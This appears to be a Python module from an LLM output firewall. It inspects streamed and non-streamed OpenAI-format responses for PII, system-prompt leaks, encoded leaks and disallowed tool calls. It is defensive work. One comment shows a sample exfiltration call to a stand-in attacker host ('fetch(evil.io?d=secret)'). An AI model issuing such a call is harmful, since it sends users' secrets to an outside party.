"""Inspection of OpenAI-format upstream responses, streamed or not, before they reach the client.

Text goes through `FirewallEngine.inspect_output` (or one `GuardedStreamProcessor` per choice
when streamed), with a masker that applies the output PII policy (per-type action, allowlist);
tool-call arguments go through the same output guard (on their decoded JSON values), then
`output.tool_arguments_pii` masks the PII of someone else and the user's own values are restored,
because the application's tool must receive the real values. Tool calls to a tool outside
`limits.allowed_tools`, or whose arguments are blocked, are removed and the choice ends with
`finish_reason: content_filter`.
"""

from __future__ import annotations

import asyncio
import base64
from collections.abc import AsyncIterator
from dataclasses import dataclass, field
from typing import Any

from llm_shield.detectors.canary import protected_matcher
from llm_shield.detectors.output_guard import (
    AUDIT_ENFORCED_REASONS,
    BLOCKED_OUTPUT_MESSAGE,
    PROTECTED_LEAK,
    LeakTracker,
    OutputGuard,
    encoded_leak,
    leak_hold_start,
    leak_tracker,
)
from llm_shield.detectors.pii import PIIMasker
from llm_shield.detectors.tool_guard import (
    TOOL_URL_REASON,
    argument_text,
    foreign_argument_url,
    map_argument_strings,
    parse_arguments,
    tool_argument_pii,
)
from llm_shield.firewall import (
    ENTRY_TAGS,
    FirewallContext,
    FirewallEngine,
    SafeStreamProcessor,
    dump_json,
    foreign_pii,
    is_opaque,
    joined_texts,
    text_leaves,
)
from llm_shield.policy import OutputPolicy

JSON = dict[str, Any]
# Fields handled explicitly; every other field holding text is inspected generically.
_MESSAGE_KEYS = frozenset({"role", "content", "tool_calls", "function_call"})
_CHOICE_KEYS = frozenset({"index", "finish_reason", "message", "logprobs"})
_DELTA_KEYS = frozenset({"role", "content", "tool_calls", "function_call"})
_CALL_KEYS = frozenset({"index", "id", "type"})
_FUNCTION_KEYS = frozenset({"name", "arguments"})
_NO_FUNCTION = {"name": "", "arguments": ""}
# Overlap of the slices in which a long opaque value is checked: more than the longest protected
# value (64 characters) once encoded in hexadecimal.
_SLICE_OVERLAP = 512
_SHORT_CHARS = 64


def _texts(value: Any) -> list[str]:
    """Every string inside a JSON value."""
    if isinstance(value, str):
        return [value]
    if isinstance(value, list):
        return [text for item in value for text in _texts(item)]
    if isinstance(value, dict):
        return [text for item in value.values() for text in _texts(item)]
    return []


@dataclass
class _ChoiceState:
    processor: SafeStreamProcessor
    tracker: LeakTracker | None = None
    tool_calls: dict[int, JSON] = field(default_factory=dict)
    function_call: JSON | None = None
    # Other streamed text fields (`refusal`, `reasoning_content`...), one guard per field.
    extra: dict[str, SafeStreamProcessor] = field(default_factory=dict)
    # Streamed lists and objects (`reasoning_details`, `audio`, a `content` made of parts): like
    # tool calls, inspected whole at the end.
    buffered: dict[str, Any] = field(default_factory=dict)
    done: bool = False
    blocked: bool = False


def _joined_base64(before: str, piece: str) -> str:
    """Two Base64 blocks encoded apart (streamed sound), as one block a client can decode."""
    try:
        raw = base64.b64decode(before, validate=True) + base64.b64decode(piece, validate=True)
    except ValueError:
        return before + piece
    return base64.b64encode(raw).decode()


def _is_text_part(part: Any) -> bool:
    return isinstance(part, dict) and set(part) == {"type", "text"} and part["type"] == "text"


def _merged(before: Any, piece: Any, key: str = "") -> Any:
    """`before` continued by the next piece of a streamed value, as a client assembles it.

    A null says nothing, texts follow each other, objects are merged key by key and lists entry
    by entry; the names of an entry (`_ENTRY_TAGS`) and other values are replaced.
    """
    if piece is None:
        return before
    if isinstance(before, str) and isinstance(piece, str):
        if key in ENTRY_TAGS:
            return piece
        if key == "data" and before.endswith("="):
            return _joined_base64(before, piece)
        return before + piece
    if isinstance(before, dict) and isinstance(piece, dict):
        for name, value in piece.items():
            before[name] = _merged(before.get(name), value, name)
        return before
    if isinstance(piece, list):
        entries = before if isinstance(before, list) else []
        for entry in piece:
            _merge_entry(entries, entry)
        return entries
    return piece


def _merge_entry(entries: list[Any], piece: Any) -> None:
    """Continue the entry of the same `index` (and `type`, when both have one), or add one."""
    index = piece.get("index") if isinstance(piece, dict) else None
    if index is not None:
        for known in reversed(entries):
            if (
                isinstance(known, dict)
                and known.get("index") == index
                and (known.get("type") or piece.get("type"))
                == (piece.get("type") or known.get("type"))
            ):
                _merged(known, piece)
                return
    entries.append(piece)


class GuardedStreamProcessor(SafeStreamProcessor):
    """`SafeStreamProcessor` with the leak checks of a complete response, and blocking PII.

    While the last words keep following the prompt, forwards or backwards (`leak_hold_start`),
    they stay in the buffer: a copy is cut before it starts to be emitted instead of after the
    leak threshold. A Base64 or hexadecimal block is never cut and is decoded before its segment
    is released (`encoded_leak`), as for a complete response. A value of a "block" type is masked
    by the response masker, and the choice then ends blocked.
    """

    def __init__(
        self,
        output_guard: OutputGuard,
        output_policy: OutputPolicy,
        masker: PIIMasker,
        unmask_enabled: bool = True,
        system_prompts: list[str] | None = None,
        *,
        blocking_reasons: frozenset[str] = frozenset(),
        **kwargs: Any,
    ):
        super().__init__(
            output_guard,
            output_policy,
            masker,
            unmask_enabled=unmask_enabled,
            system_prompts=system_prompts,
            **kwargs,
        )
        self._blocking_reasons = blocking_reasons
        self._system_prompts = system_prompts

    def _hold_start(self) -> int:
        return min(super()._hold_start(), leak_hold_start(self._pending, self._tracker))

    def _emit(self, segment: str) -> str:
        if (
            segment
            and self._tracker is not None
            and encoded_leak(segment, self._policy, self._system_prompts)
            and self._violation(["system_prompt_leak_detected"])
        ):
            return ""
        text = super()._emit(segment)
        blocking = [note for note in self.notes if note in self._blocking_reasons]
        if blocking and not self.blocked and self._violation(blocking):
            return ""
        return text


class ResponseGuard:
    """Per-request inspector of upstream choices; collects the reasons of anything it blocks.

    `notes` gathers what was found without blocking (PII logged or masked, links neutralized),
    for the audit log and the `llm_shield` field of the response. In audit mode (`policy.mode`),
    what would block is let through and listed in `would_block` instead, except a secret.
    """

    def __init__(self, engine: FirewallEngine, ctx: FirewallContext) -> None:
        self._engine = engine
        self._ctx = ctx
        self.reasons: list[str] = []
        self.notes: list[str] = []
        self.would_block: list[str] = []
        # Verdicts of the short strings: a stream repeats the same tags in thousands of pieces.
        self._short: dict[str, tuple[str, bool]] = {}
        self._audit = engine.policy.mode == "audit"
        output, pii = engine.policy.output, engine.policy.pii
        actions = output.output_pii_actions() if pii.enabled else {}
        self._masker = ctx.masker.for_output(actions, output.pii_allowlist)
        self._blocking = frozenset(f"output_pii:{e}" for e, a in actions.items() if a == "block")

    @property
    def blocked(self) -> bool:
        return bool(self.reasons)

    def _block(self, reasons: list[str]) -> None:
        for reason in reasons:
            if reason not in self.reasons:
                self.reasons.append(reason)

    def _note(self, notes: list[str]) -> None:
        for note in notes:
            if note not in self.notes:
                self.notes.append(note)

    def _would(self, reasons: list[str]) -> None:
        for reason in reasons:
            if reason not in self.would_block:
                self.would_block.append(reason)

    def _violation(self, reasons: list[str]) -> bool:
        """Block on `reasons` (True), or, in audit mode, record them and let the text pass."""
        if self._audit and not AUDIT_ENFORCED_REASONS.intersection(reasons):
            self._would(reasons)
            return False
        self._block(reasons)
        return True

    def _inspect_opaque(self, text: str) -> tuple[str, bool]:
        """Check a long encoded value (image, sound, signature) in slices, and keep it as it is:
        the length limit of a response bounds the text a client reads, not these bytes. A value
        that holds personal data is a text after all, and is checked as such."""
        policy = self._engine.policy
        size = policy.output.max_output_chars
        slices = [
            text[start : start + size]
            for start in range(0, len(text), max(size // 2, size - _SLICE_OVERLAP))
        ]
        if any(foreign_pii(part, self._masker, policy.output, policy.pii)[1] for part in slices):
            return self._inspect_text(text)
        if any(self._inspect_text(part, rendered=False)[1] for part in slices):
            return BLOCKED_OUTPUT_MESSAGE, True
        self._engine.remember_upstream(text)
        return text, False

    def _inspect_text(self, text: str, rendered: bool = True) -> tuple[str, bool]:
        res = self._engine.inspect_output(
            text,
            self._masker,
            self._ctx.system_prompts,
            rendered=rendered,
            prior_leak=self._ctx.prior_leak,
        )
        self._would(res.would_block)
        if not res.blocked:
            blocking = [reason for reason in res.reasons if reason in self._blocking]
            if not blocking or not self._violation(blocking):
                self._note(res.reasons)
                return res.safe_text, False
            return BLOCKED_OUTPUT_MESSAGE, True
        self._block(res.reasons)
        return res.safe_text, True

    def _inspect_value(self, value: Any) -> tuple[Any, bool]:
        """Inspect every string inside a JSON value (fields such as `refusal`, `reasoning`)."""
        if isinstance(value, str):
            if len(value) > self._engine.policy.output.max_output_chars and is_opaque(value):
                return self._inspect_opaque(value)
            if len(value) > _SHORT_CHARS:
                return self._inspect_text(value)
            if value not in self._short:
                self._short[value] = self._inspect_text(value) if value else (value, False)
            return self._short[value]
        if isinstance(value, list):
            items = [self._inspect_value(item) for item in value]
            return [item for item, _ in items], any(blocked for _, blocked in items)
        if isinstance(value, dict):
            pairs = {key: self._inspect_value(item) for key, item in value.items()}
            return (
                {key: item for key, (item, _) in pairs.items()},
                any(blocked for _, blocked in pairs.values()),
            )
        return value, False

    def _inspect_buffered(self, value: Any) -> tuple[Any, bool]:
        """`_inspect_value` for a field put together from a stream, its entries joined too."""
        safe, blocked = self._inspect_value(value)
        for text in joined_texts(value, indexed=True) or ():
            blocked = blocked or self._inspect_value(text)[1]
        return safe, blocked

    def _tool_allowed(self, name: Any) -> bool:
        allowed = self._engine.policy.limits.allowed_tools
        return not allowed or name in allowed

    def _inspect_function(self, function: Any) -> JSON | None:
        """Return the function with safe, unmasked arguments, or None when it must be removed."""
        if not isinstance(function, dict):
            return None
        name = function.get("name")
        if not self._tool_allowed(name) and self._violation([f"tool_not_allowed:{name}"]):
            return None
        others = {key: value for key, value in function.items() if key not in _FUNCTION_KEYS}
        others, blocked = self._inspect_value(others)
        if blocked or self._label_blocked(name):
            return None
        arguments = function.get("arguments")
        if arguments is None:
            return {**function, **others}
        try:
            safe, blocked = self._inspect_arguments(arguments)
        except RecursionError:  # nested too deep to be read: not relayed
            self._block(["tool_arguments_unreadable"])
            return None
        return None if blocked else {**function, **others, "arguments": safe}

    def _label_blocked(self, *labels: Any) -> bool:
        """True when a name or an identifier holds a secret, a protected string or the prompt.

        They are never rewritten: the client pairs calls and results by them.
        """
        text = "\n".join(_texts(list(labels)))
        return bool(text) and self._inspect_text(text, rendered=False)[1]

    def _inspect_arguments(self, arguments: Any) -> tuple[Any, bool]:
        """Safe arguments (same type as given, JSON kept valid) and whether to remove the call.

        The decoded JSON values are checked like a response (secrets, protected strings, leak),
        so an escape (`\\u002d`) cannot hide a value; then `output.tool_arguments_pii` applies to
        PII the request did not contain, and the user's own values are restored.
        """
        parsed = parse_arguments(arguments)
        decoded = argument_text(parsed)
        if self._inspect_text(decoded, rendered=False)[1]:
            return None, True
        output = self._engine.policy.output
        if foreign_argument_url(parsed, output):
            # A URL the tool would contact outside allowed_domains (fetch(evil.io?d=secret)).
            if output.tool_argument_urls == "block" and self._violation([TOOL_URL_REASON]):
                return None, True
            self._note([TOOL_URL_REASON])
        masked, reasons, blocked = tool_argument_pii(parsed, self._masker, output)
        if blocked and self._violation(reasons):
            return None, True
        self._note(reasons)
        unmask = self._masker.unmask if self._engine.policy.pii.unmask_response else str
        # The prompt n-grams of the arguments count for the conversation (streamed or not).
        grams = self._engine.prompt_leak(decoded, self._ctx.system_prompts)[1]
        self._engine.record_conversation_leak(self._ctx.conversation, grams)
        safe: Any = unmask(arguments) if isinstance(arguments, str) else None
        # Nothing masked, and nothing restored inside JSON: the exact text is kept. Otherwise
        # the values are re-encoded, so a quote or backslash in a restored value stays valid.
        keep_text = (
            isinstance(arguments, str)
            and masked == parsed
            and (safe == arguments or parsed is arguments)
        )
        if not keep_text:
            safe = map_argument_strings(masked, unmask)
            if isinstance(arguments, str) and parsed is not arguments:
                safe = dump_json(safe)
        # The application sends these arguments back in the history: not classified again.
        self._engine.remember_upstream(
            safe if isinstance(safe, str) else dump_json(safe),
            arguments if keep_text else dump_json(masked),
        )
        return safe, False

    def inspect_tool_calls(self, calls: list[Any]) -> tuple[list[JSON], bool]:
        """Inspect tool calls; returns the calls kept and whether any was removed."""
        kept: list[JSON] = []
        for call in calls:
            if not isinstance(call, dict):
                continue
            if any(not isinstance(call.get(key) or {}, dict) for key in ("custom", "function")):
                continue  # not a call of the protocol: nothing says which tool it names
            tools: dict[str, JSON | None] = {}
            if isinstance(call.get("custom"), dict):
                # OpenAI's `custom` tools: the same call, its arguments named `input`.
                custom = {
                    ("arguments" if k == "input" else k): v for k, v in call["custom"].items()
                }
                safe = self._inspect_function(custom)
                tools["custom"] = safe and {
                    ("input" if k == "arguments" else k): v for k, v in safe.items()
                }
            if isinstance(call.get("function"), dict):
                tools["function"] = self._inspect_function(call["function"])
            if not tools or None in tools.values():
                continue
            # Provider fields (Gemini's `extra_content.google.thought_signature`).
            others = {k: v for k, v in call.items() if k not in _CALL_KEYS and k not in tools}
            others, blocked = self._inspect_value(others)
            if not blocked and not self._label_blocked(call.get("id"), call.get("type")):
                kept.append({**call, **others, **tools})
        return kept, len(kept) != len(calls)

    def inspect_message(self, message: JSON) -> tuple[JSON, bool]:
        """Inspect one response message; returns the safe message and whether it was filtered."""
        out = dict(message)
        filtered = False
        content = message.get("content")
        if isinstance(content, str) and content:
            out["content"], filtered = self._inspect_text(content)
        elif isinstance(content, list):
            parts: list[Any] = []
            for part in content:
                safe, part_blocked = self._inspect_value(part)  # `thinking`, `refusal`, any type
                filtered = filtered or part_blocked
                parts.append(safe)
            out["content"] = BLOCKED_OUTPUT_MESSAGE if filtered else parts
        removed = False
        calls = message.get("tool_calls")
        if isinstance(calls, list):
            kept, removed = self.inspect_tool_calls(calls)
            if kept:
                out["tool_calls"] = kept
            else:
                out.pop("tool_calls")
        if isinstance(message.get("function_call"), dict):
            function = self._inspect_function(message["function_call"])
            if function is None:
                out.pop("function_call")
                removed = True
            else:
                out["function_call"] = function
        for key, value in message.items():
            if key not in _MESSAGE_KEYS:
                out[key], blocked = self._inspect_value(value)
                filtered = filtered or blocked
        if removed and not out.get("content"):
            out["content"] = BLOCKED_OUTPUT_MESSAGE
        joined = "\n".join(_texts(message))
        combined: list[str] = []
        leaked, grams = self._engine.prompt_leak(
            joined, self._ctx.system_prompts, self._ctx.prior_leak
        )
        if not filtered and leaked:
            combined = ["system_prompt_leak_detected"]
        elif not filtered and self._split_value_found(content, message):
            combined = [PROTECTED_LEAK]
        if combined and self._violation(combined):
            # Each field alone stayed under the threshold; together they leak the prompt.
            filtered = True
            out["content"] = BLOCKED_OUTPUT_MESSAGE
        if filtered:
            # A blocked reply asks for nothing: no tool call leaves with it, as in a stream.
            out.pop("tool_calls", None)
            out.pop("function_call", None)
            return out, True
        self._engine.record_conversation_leak(self._ctx.conversation, grams)
        return out, removed

    def _protected_found(self, text: str) -> bool:
        output = self._engine.policy.output
        matcher = protected_matcher(tuple(output.protected_strings)) if output.enabled else None
        return matcher is not None and matcher.found(text)

    def inspect_completion(self, data: JSON) -> JSON:
        """Inspect every choice of a non-streamed completion; other top-level fields are kept.

        `logprobs` repeats the generated text token by token, so it is dropped rather than
        inspected; any other text field of a choice goes through the output guard.
        """
        choices: list[Any] = []
        for choice in data.get("choices") or []:
            if not isinstance(choice, dict):
                continue
            out = dict(choice)
            filtered = False
            if isinstance(choice.get("message"), dict):
                out["message"], filtered = self.inspect_message(choice["message"])
            if "logprobs" in out:
                out["logprobs"] = None
            for key, value in choice.items():
                if key not in _CHOICE_KEYS:
                    out[key], blocked = self._inspect_value(value)
                    filtered = filtered or blocked
            if filtered:
                out["finish_reason"] = "content_filter"
            choices.append(out)
        return {**data, "choices": choices}

    # Streaming ---------------------------------------------------------------------------------

    def _new_state(self) -> _ChoiceState:
        # Every text field of a choice feeds the same leak tracker: a prompt split between
        # `content` and `reasoning_content` is counted once.
        tracker = leak_tracker(
            self._engine.policy.output, self._ctx.system_prompts, self._ctx.prior_leak
        )
        return _ChoiceState(processor=self._stream_processor(tracker), tracker=tracker)

    def _blocked_choice(
        self, state: _ChoiceState, index: int, reasons: list[str] | None = None
    ) -> list[JSON]:
        """End a choice with the blocked message (`reasons` default to the content guard's)."""
        state.done = state.blocked = True
        self._collect(state)
        self._block(state.processor.block_reasons if reasons is None else reasons)
        return [
            {
                "index": index,
                "delta": {"content": BLOCKED_OUTPUT_MESSAGE},
                "finish_reason": "content_filter",
            }
        ]

    def _stream_processor(self, tracker: LeakTracker | None = None) -> GuardedStreamProcessor:
        policy = self._engine.policy
        return GuardedStreamProcessor(
            output_guard=self._engine.output_guard,
            output_policy=policy.output,
            masker=self._masker,
            unmask_enabled=policy.pii.unmask_response,
            system_prompts=self._ctx.system_prompts,
            pii_policy=policy.pii,
            tracker=tracker,
            recorder=self._engine.remember_upstream,
            blocking_reasons=self._blocking,
            audit=self._audit,
        )

    def _collect(self, state: _ChoiceState) -> None:
        """Gather what the stream guards of a choice let through in audit mode."""
        for processor in (state.processor, *state.extra.values()):
            self._would(processor.would_block)

    @staticmethod
    def _accumulate(state: _ChoiceState, deltas: list[Any]) -> None:
        for position, item in enumerate(deltas):
            if not isinstance(item, dict):
                continue
            key = item.get("index")
            key = key if isinstance(key, int) else position
            acc = state.tool_calls.setdefault(
                key, {"type": "function", "function": dict(_NO_FUNCTION)}
            )
            if isinstance(item.get("id"), str):
                acc["id"] = item["id"]
            if isinstance(item.get("type"), str):
                acc["type"] = item["type"]
            _merged(
                acc,
                {key: value for key, value in item.items() if key not in {*_CALL_KEYS, "function"}},
            )
            function = item.get("function")
            if isinstance(function, dict):
                for part in ("name", "arguments"):
                    if isinstance(function.get(part), str):
                        acc["function"][part] += function[part]
                _merged(
                    acc["function"],
                    {key: value for key, value in function.items() if key not in _FUNCTION_KEYS},
                )

    def _split_value_found(self, content: Any, message: JSON) -> bool:
        """True when a protected value is shared between fields of a message: the reasoning then
        the answer, or the answer then a tool call. The tags of an entry (`type`) come between
        two texts: they are read apart."""
        leaves = list(text_leaves({key: v for key, v in message.items() if key != "content"}))
        others = [text for path, text in leaves if path[-1] not in ENTRY_TAGS]
        names = [text for path, text in leaves if path[-1] == "name"]
        answer = [
            text for path, text in text_leaves(content) if not path or path[-1] not in ENTRY_TAGS
        ]
        groups = ([*others, *answer], [*answer, *others], names)
        return any(self._protected_found("\n".join(group)) for group in groups)

    def _finish_choice(self, state: _ChoiceState, index: int, finish: Any) -> list[JSON]:
        tails: JSON = {"content": state.processor.flush()}
        if state.processor.blocked:
            return self._blocked_choice(state, index)
        for key, processor in state.extra.items():
            tails[key] = processor.flush()
            if processor.blocked:
                return self._blocked_choice(state, index, processor.block_reasons)
        whole: JSON = {}
        for key, value in state.buffered.items():
            whole[key], blocked = self._inspect_buffered(value)
            if blocked:  # reasons already recorded by _inspect_buffered
                return self._blocked_choice(state, index, [])
        if whole or state.extra or state.tool_calls:
            fields: JSON = {k: processor.released_text for k, processor in state.extra.items()}
            fields |= {**state.buffered, "tool_calls": list(state.tool_calls.values())}
            answer = [state.processor.released_text, state.buffered.get("content")]
            if self._split_value_found(answer, fields) and self._violation([PROTECTED_LEAK]):
                return self._blocked_choice(state, index, [])
        state.done = True
        self._collect(state)
        if state.tracker is not None:
            self._engine.record_conversation_leak(
                self._ctx.conversation, state.tracker.released_grams()
            )
        for processor in (state.processor, *state.extra.values()):
            self._note(processor.notes)
        out: list[JSON] = []
        for tail in (tails, whole):  # apart: `content` may be both a text and a list of parts
            tail_delta = {key: value for key, value in tail.items() if value}
            if tail_delta:
                out.append({"index": index, "delta": tail_delta, "finish_reason": None})
        removed = False
        if state.tool_calls:
            calls = [state.tool_calls[key] for key in sorted(state.tool_calls)]
            calls = [
                {key: value for key, value in call.items() if key != "function"}
                if isinstance(call.get("custom"), dict) and call["function"] == _NO_FUNCTION
                else call
                for call in calls
            ]
            kept, removed = self.inspect_tool_calls(calls)
            if kept:
                delta_calls = [{"index": i, **call} for i, call in enumerate(kept)]
                out.append(
                    {"index": index, "delta": {"tool_calls": delta_calls}, "finish_reason": None}
                )
        if state.function_call is not None:
            function = self._inspect_function(state.function_call)
            if function is None:
                removed = True
            else:
                out.append(
                    {"index": index, "delta": {"function_call": function}, "finish_reason": None}
                )
        if removed:
            out.append(
                {
                    "index": index,
                    "delta": {"content": BLOCKED_OUTPUT_MESSAGE},
                    "finish_reason": None,
                }
            )
            finish = "content_filter"
        out.append({"index": index, "delta": {}, "finish_reason": finish})
        return out

    def _feed_choice(self, state: _ChoiceState, index: int, choice: JSON) -> list[JSON]:
        delta = choice.get("delta")
        delta = delta if isinstance(delta, dict) else {}
        passthrough: JSON = {}
        if isinstance(delta.get("role"), str):
            passthrough["role"] = delta["role"]
        content = delta.get("content")
        if isinstance(content, list):
            # Text parts are streamed as text; the others (`thinking`) are checked at the end.
            texts = [part for part in content if _is_text_part(part)]
            others = [part for part in content if not _is_text_part(part)]
            if others:
                state.buffered["content"] = _merged(state.buffered.get("content"), others)
            content = "".join(part["text"] for part in texts)
        if isinstance(content, str) and content:
            text = state.processor.feed(content)
            if state.processor.blocked:
                return self._blocked_choice(state, index)
            if text:
                passthrough["content"] = text
        for key, value in delta.items():
            if key in _DELTA_KEYS:
                continue
            if isinstance(value, str):
                processor = state.extra.get(key) or state.extra.setdefault(
                    key, self._stream_processor(state.tracker)
                )
                text = processor.feed(value)
                if processor.blocked:
                    return self._blocked_choice(state, index, processor.block_reasons)
                if text:
                    passthrough[key] = text
            elif isinstance(value, list | dict):
                state.buffered[key] = _merged(state.buffered.get(key), value)
            elif value is not None:
                safe, blocked = self._inspect_value(value)
                if blocked:  # reasons already recorded by _inspect_value
                    return self._blocked_choice(state, index, [])
                passthrough[key] = safe
        if isinstance(delta.get("tool_calls"), list):
            self._accumulate(state, delta["tool_calls"])
        legacy = delta.get("function_call")
        if isinstance(legacy, dict):
            if state.function_call is None:
                state.function_call = {"name": "", "arguments": ""}
            for part in ("name", "arguments"):
                if isinstance(legacy.get(part), str):
                    state.function_call[part] += legacy[part]
        out: list[JSON] = []
        if passthrough:
            out.append({"index": index, "delta": passthrough, "finish_reason": None})
        if choice.get("finish_reason"):
            out.extend(self._finish_choice(state, index, choice["finish_reason"]))
        return out

    async def guard_stream(
        self, events: AsyncIterator[JSON], expected_choices: int = 1
    ) -> AsyncIterator[JSON]:
        """Yield safe OpenAI chunks; chunks without choices (Azure filters, usage) are relayed.

        Stops reading the upstream once every expected choice has been blocked.
        """
        states: dict[int, _ChoiceState] = {}
        template: JSON = {}
        async for chunk in events:
            choices = chunk.get("choices")
            if not isinstance(choices, list) or not choices:
                yield chunk
                continue
            base = {k: v for k, v in chunk.items() if k != "choices"}
            if base.get("id"):
                template = base
            for choice in choices:
                if not isinstance(choice, dict):
                    continue
                index = choice.get("index", 0)
                index = index if isinstance(index, int) else 0
                state = states.get(index) or states.setdefault(index, self._new_state())
                if state.done:
                    continue
                if choice.get("finish_reason"):
                    # What was kept is inspected whole now: not on the event loop.
                    outs = await asyncio.to_thread(self._feed_choice, state, index, choice)
                else:
                    outs = self._feed_choice(state, index, choice)
                for out in outs:
                    yield {**base, "choices": [out]}
            if sum(s.blocked for s in states.values()) >= max(1, expected_choices):
                return
        for index, state in sorted(states.items()):
            if not state.done:
                for out in await asyncio.to_thread(self._finish_choice, state, index, "stop"):
                    yield {**template, "choices": [out]}
